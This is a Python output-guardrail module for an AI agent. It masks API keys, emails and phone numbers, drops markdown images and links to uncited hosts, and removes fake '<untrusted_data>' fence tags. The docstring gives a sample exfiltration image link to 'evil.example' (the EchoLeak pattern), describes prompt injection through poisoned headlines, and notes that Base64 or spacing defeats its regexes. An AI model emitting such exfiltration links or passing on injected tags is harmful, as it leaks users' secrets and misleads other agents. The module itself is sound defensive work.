"""Output guardrail: the last check before an agent's answer reaches a person.

The fence (harness.fence) protects what goes INTO the model. This module protects what comes OUT of it.
Even a well-behaved model can repeat something dangerous that it read in the data:

  1. secrets       an API key or token pasted into a document, a log or a tool result
  2. personal data e-mail addresses and phone numbers (data minimisation: the answer does not need them)
  3. exfiltration  a markdown image or link to an unknown site. A chat UI fetches images automatically, so
                   ![x](https://evil.example/?d=<secret>) sends data out the moment the answer is shown,
                   without a single click. This is the "EchoLeak" pattern (2025). We keep only links to sites
                   the agent actually cited, plus gdeltproject.org.
  4. fake fences   "<untrusted_data>" tags copied from a poisoned headline. They mean nothing to a person and
                   could fool the next agent that reads this answer (the briefing supervisor reads the analyst).

    safe_text, findings = check_output("Mail me at a@b.com")   # -> ("Mail me at [email removed]", ["pii:email"])

These are regular expressions: fast, offline and easy to read, but easy to beat (Base64, spaced-out letters).
Production systems add a trained classifier behind the same interface. Regex is the floor, not the ceiling.
"""
from __future__ import annotations

import re
from collections.abc import Iterable
from urllib.parse import urlparse

# Sites that may always appear as links or images in an answer: GDELT itself.
ALWAYS_ALLOWED = ("gdeltproject.org",)

# (finding code, pattern). Order matters: the Anthropic key also starts with "sk-", so it is checked first.
SECRETS = [
    ("secret:anthropic_key", re.compile(r"\bsk-ant-[A-Za-z0-9_\-]{20,}")),
    ("secret:openai_key", re.compile(r"\bsk-(?:proj-)?[A-Za-z0-9_\-]{20,}")),
    ("secret:databricks_token", re.compile(r"\bdapi[0-9a-f]{32}(?:-\d+)?\b")),
    ("secret:github_token", re.compile(r"\b(?:ghp_[A-Za-z0-9]{36}|github_pat_[A-Za-z0-9_]{22,})\b")),
    ("secret:aws_key", re.compile(r"\bAKIA[0-9A-Z]{16}\b")),
    ("secret:private_key", re.compile(r"-----BEGIN [A-Z ]*PRIVATE KEY-----.*?-----END [A-Z ]*PRIVATE KEY-----", re.S)),
]
EMAIL = re.compile(r"\b[A-Za-z0-9._%+-]+@[A-Za-z0-9.-]+\.[A-Za-z]{2,}\b")
# A phone number: "+20 2 1234 5678" or "(212) 555-0100". It must start with + or (area code), so dates (2026-12-30),
# counts (1,234) and tone values (+3.1) are never mistaken for one.
PHONE = re.compile(r"(?<![\w+])(?:\+\d{1,3}|\(\d{2,4}\))[\s.-]?\d{1,4}(?:[\s.-]?\d{2,4}){1,4}(?![\w])")
IMAGE = re.compile(r"!\[([^\]]*)\]\(\s*<?([^)\s>]*)>?[^)]*\)")        # ![alt](url "title")
LINK = re.compile(r"\[([^\]]*)\]\(\s*<?([^)\s>]*)>?[^)]*\)")           # [label](url "title")
FENCE_TAG = re.compile(r"</?\s*untrusted_data\s*>", re.I)


def _host(url: str) -> str:
    return (urlparse(url.strip()).hostname or "").lower().removeprefix("www.")


def _allowed(url: str, hosts: set[str]) -> bool:
    """True for an http(s) link to an allowed site or one of its sub-domains (news.example.com for example.com)."""
    if urlparse(url.strip()).scheme not in ("http", "https"):     # javascript:, data:, mailto: are never allowed
        return False
    host = _host(url)
    return any(host == h or host.endswith("." + h) for h in hosts)


def check_output(text: str, *, sources: Iterable[str] = ()) -> tuple[str, list[str]]:
    """Return (safe text, finding codes). The codes say what was changed, e.g. ["secret:aws_key", "exfil:image"].

    sources: URLs the agent cited (trace.citations). Links to their sites are kept; with none given, only
    gdeltproject.org is allowed. An empty findings list means the text came back unchanged.
    """
    findings: list[str] = []

    def found(code: str) -> None:
        if code not in findings:
            findings.append(code)

    hosts = set(ALWAYS_ALLOWED) | {_host(u) for u in sources if _host(u)}

    # 1. fake fence tags: data posing as the end of the data
    if FENCE_TAG.search(text):
        text = FENCE_TAG.sub("", text)
        found("injection:fence_tag")

    # 2. images and links to unknown sites (images first: "![a](b)" also looks like a link)
    def drop_image(m: re.Match[str]) -> str:
        if _allowed(m.group(2), hosts):
            return m.group(0)
        found("exfil:image")
        return ""                                                 # an image is removed completely

    def drop_link(m: re.Match[str]) -> str:
        if _allowed(m.group(2), hosts):
            return m.group(0)
        found("exfil:link")
        return m.group(1)                                         # a link keeps its words, loses its address

    text = LINK.sub(drop_link, IMAGE.sub(drop_image, text))

    # 3. secrets
    for code, pattern in SECRETS:
        if pattern.search(text):
            text = pattern.sub("[secret removed]", text)
            found(code)

    # 4. personal data
    if EMAIL.search(text):
        text = EMAIL.sub("[email removed]", text)
        found("pii:email")

    def mask_phone(m: re.Match[str]) -> str:
        if sum(c.isdigit() for c in m.group(0)) < 8:              # too short to be a phone number
            return m.group(0)
        found("pii:phone")
        return "[phone removed]"

    text = PHONE.sub(mask_phone, text)
    return text, findings
